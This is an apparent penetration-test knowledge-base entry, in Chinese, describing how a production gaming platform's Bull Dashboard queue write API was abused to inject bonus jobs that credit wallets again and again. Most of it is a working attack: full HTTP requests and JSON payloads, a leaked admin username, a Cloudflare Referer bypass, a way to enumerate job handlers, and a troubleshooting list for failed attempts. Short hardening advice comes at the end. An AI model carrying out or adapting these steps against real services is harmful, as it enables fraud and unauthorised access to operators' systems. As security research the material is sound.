# Bull Dashboard 队列写接口 → OptimoveBonus 作业注入 → 钱包真实入账（可重复铸币）

## 一、漏洞形态
- 生产环境 Bull Dashboard（`https://dashboard.<主域>/dashboard`）只有一层静态 **HTTP Basic**，
  凭据明文硬编码在 dev 前端 bundle 且 dev/prod 复用（获取方法见知识库 id=839）。
- 面板 **未置只读**（`readOnlyMode:false`、`allowRetries:true`），队列写接口
  `POST /dashboard/api/queues/{queue}/add` 完全开放。
- 向 **Optimove-Bonus** 队列注入 `name=OptimoveBonus` 的作业，`data` 中以下字段全部由攻击者控制：
  - `customerID`：`PROD_<userId>`（目标玩家 ID）
  - `promoCode`：促销码数组（示例 `["0821"]`）
  - `campaignId`：活动 ID（示例 `2.425`）
- worker 消费该作业后，通过 Optimove 促销链路对目标玩家钱包**真实入账**：+5000 GC、+10 BSC。
- **去重键包含 campaignId** ⇒ 同一 promoCode 只换 campaignId 就能对同一账号反复入账，构成无限铸币。
- 同一接口可注入任意 handler（例如 `GrantFreeSpinJob`，worker 会真实调用游戏 provider）。

## 二、前置条件
1. Bull Dashboard Basic 凭据（`username=havanaAdminJob`、`password=<REDACTED>`），
   来自 dev 站前端 chunk，prod 复用；无凭据访问写接口返回 401。
2. 目标 dashboard 前置 Cloudflare 时，CF 只校验 **Referer 包含主域子串**，需带浏览器 UA；
   请求固定走直连（`--noproxy '*'` 或 `--resolve`），避免代理出口漂移导致 401/403 抖动。
3. 一个可控/授权测试的玩家 `userId`（用于 `data.customerID=PROD_<userId>`），
   以及该账号的登录态 accessToken（用于前后钱包对比）。

## 三、复现步骤（实测）
### 1. 负控：确认是凭据生效
```
POST /dashboard/api/queues/Optimove-Bonus/add HTTP/2
Host: dashboard.<主域>
Referer: https://<主域>/
User-Agent: <Chrome UA>
Content-Type: application/json

{}
```
- 不带 Authorization → **401**（空体，Basic 挑战）
- 带 `-u '<user>:<pass>'` → **200**

### 2. 注入作业
```
POST /dashboard/api/queues/Optimove-Bonus/add HTTP/2
Host: dashboard.<主域>
Authorization: Basic base64(<user>:<pass>)
Referer: https://<主域>/
User-Agent: <Chrome UA>
Content-Type: application/json

{
  "name": "OptimoveBonus",
  "data": {
    "campaignId": "2.425",
    "customerID": "PROD_<userId>",
    "promoCode": ["0821"],
    "optimoveBonusData": {
      "requestId": "<uuid>",
      "customerID": "PROD_<userId>",
      "promotions": [{"name": "Relaunch Bonus", "code": "0821"}],
      "promoCode": ["0821"],
      "templateID": 1,
      "personalization": {
        "personalInfo": {"ClientCustomerId": "PROD_<userId>"},
        "player_login": {"player_id": <userId>}
      }
    }
  },
  "options": {"attempts": 1}
}
```
响应：`HTTP/2 200 {"job":{"id":"2145",...}}`

### 3. 判据 A：作业被真实消费
```
GET /dashboard/api/queues/Optimove-Bonus/2145
```
`finishedOn` 有值、`isFailed=false`、`returnValue {}` ⇒ worker 执行完成（不是入队即成功）。

### 4. 判据 B：钱包真实入账（端到端）
```
GET https://api.<主域>/api/v1/user
Authorization: Bearer <该账号 accessToken>
Referer: https://<主域>/
```
实测：`GC 50000.00 → 55000.00`、`BSC 3.00 → 13.00`、`RSC 0.00`、`PSC 0.00`（+5000 GC / +10 BSC）。

### 5. 判据 C：可重复铸币
同样的 body、同样的 `promoCode ["0821"]`，仅将 `data.campaignId`（及 `optimoveBonusData.campaignID`）
改为新值（示例 `7.777`）、`requestId` 换新 UUID，重复第 2 步：
- job 2150 completed，`returnValue {}`
- 钱包 `GC 5000.00 → 10000.00`、`BSC 10.00 → 20.00`

⇒ 去重不看 `requestId`/`promoCode`，看 `campaignId`；campaignId 可自造，故无次数上限。

### 6. 任意 handler 注入
```
POST /dashboard/api/queues/free-Spin-Queue/add
{"name":"GrantFreeSpinJob","data":{"userId":<userId>, ...}}
```
job 27 被消费并真实调用 Alea provider（返回 `403 Invalid request credential`）。
未知名 handler 则回 `Missing process handler for job type <name>` —— 可用来枚举 worker 支持的 job 类型。

## 四、判据汇总
| 现象 | 结论 |
|---|---|
| 无凭据 401 / 带 Basic 200 | 队列写接口受凭据保护，凭据有效 |
| add 返回 200 且有 job id | 作业已入队（**不等于**入账） |
| job 详情 `finishedOn` 非空 + `isFailed:false` | worker 已消费执行 |
| `/api/v1/user` 钱包 GC/BSC 增量 | 真实入账，漏洞成立 |
| 改 campaignId 后钱包再次增量 | 重复铸币成立 |

## 五、边界与阴性结论（重要，别误判为"出金"）
- **金额与币种不可客户端控制**：请求里额外注入 `gcAmount=999999.00`、`scAmount=999.00`、
  `amount=999999`、`currencyCode=RSC` → job 正常完成，但钱包仍只 +5000 GC / +10 BSC，`RSC` 恒 0。
  入账金额由服务端 promo（campaignId/promoCode 对应的配置）决定。
- **入账币种恒为 GC + BSC**：GC 为游戏币、BSC 为奖金币，不直接等于可提现现金。
- 尝试过的所有 job 类型均**未产生 RSC/PSC**，因此本漏洞是「对任意账号无限次发放活动奖金」，
  属于经济/业务逻辑风险，**不能直接认定为已打到资金面/已出金**。
- 队列中不存在 payout / withdrawal / 代付队列；面板也不泄露商户号、签名密钥、DB/Redis 连接串。
- 硬约束：仅对自建账号做写操作验证，未对真实玩家入账。

## 六、失败时的常见原因
1. **401**：忘了 Basic，或密码含 `$ # * %` 被 shell 展开 → `-u 'user:pass'` 用单引号。
2. **403 + 约 5.6KB CF 页**：Referer 不含主域子串 → 改成 `https://evil.com/<主域>`；并补 Chrome UA。
3. **200 但 job 一直 waiting / 无 finishedOn**：该队列 worker 未运行或并发被限，换队列或稍后重查。
4. **job 完成但钱包无变化**：`customerID` 少了 `PROD_` 前缀、userId 不存在、promoCode 与 campaignId
   组合在服务端配置里不存在（会静默 returnValue {}）。
5. **重复注入无第二次入账**：campaignId 没改（被去重吞掉），必须换新的 campaignId + 新 requestId。
6. **写接口 404**：注意路径是 `/queues/{queue}/add`，不是 `/add-job`（老版本 Bull Dashboard 用 add-job）。

## 七、与相近条目的区别
- **id=839**：只到「拿到凭据 + 确认写 API 存在」，明确写了未在生产执行、无出款队列。
  本条是它的下一步 —— 真正调写接口并端到端证明钱包入账与可重复铸币。
- **id=847**：`/api/v1/job/add-download-reports-job` 零凭据注入，效果是报表邮件外发（信息泄露），
  与资金无关；本条是 `/dashboard/api/queues/{q}/add` + Basic 凭据 + 钱包入账。

## 八、加固建议（报告用）
- 队列面板改 SSO + 短时 token + IP 白名单，禁止静态共享 Basic；生产置 `readOnlyMode=true`。
- 队列写接口做服务端 handler 白名单，禁止从外部构造 `name` + 任意 `data`。
- promo 发放增加幂等键（不应只看 campaignId）+ 单账号/单活动/单日累计上限 + 风控审批。
- 前端任何环境都不得携带后端管理凭据。
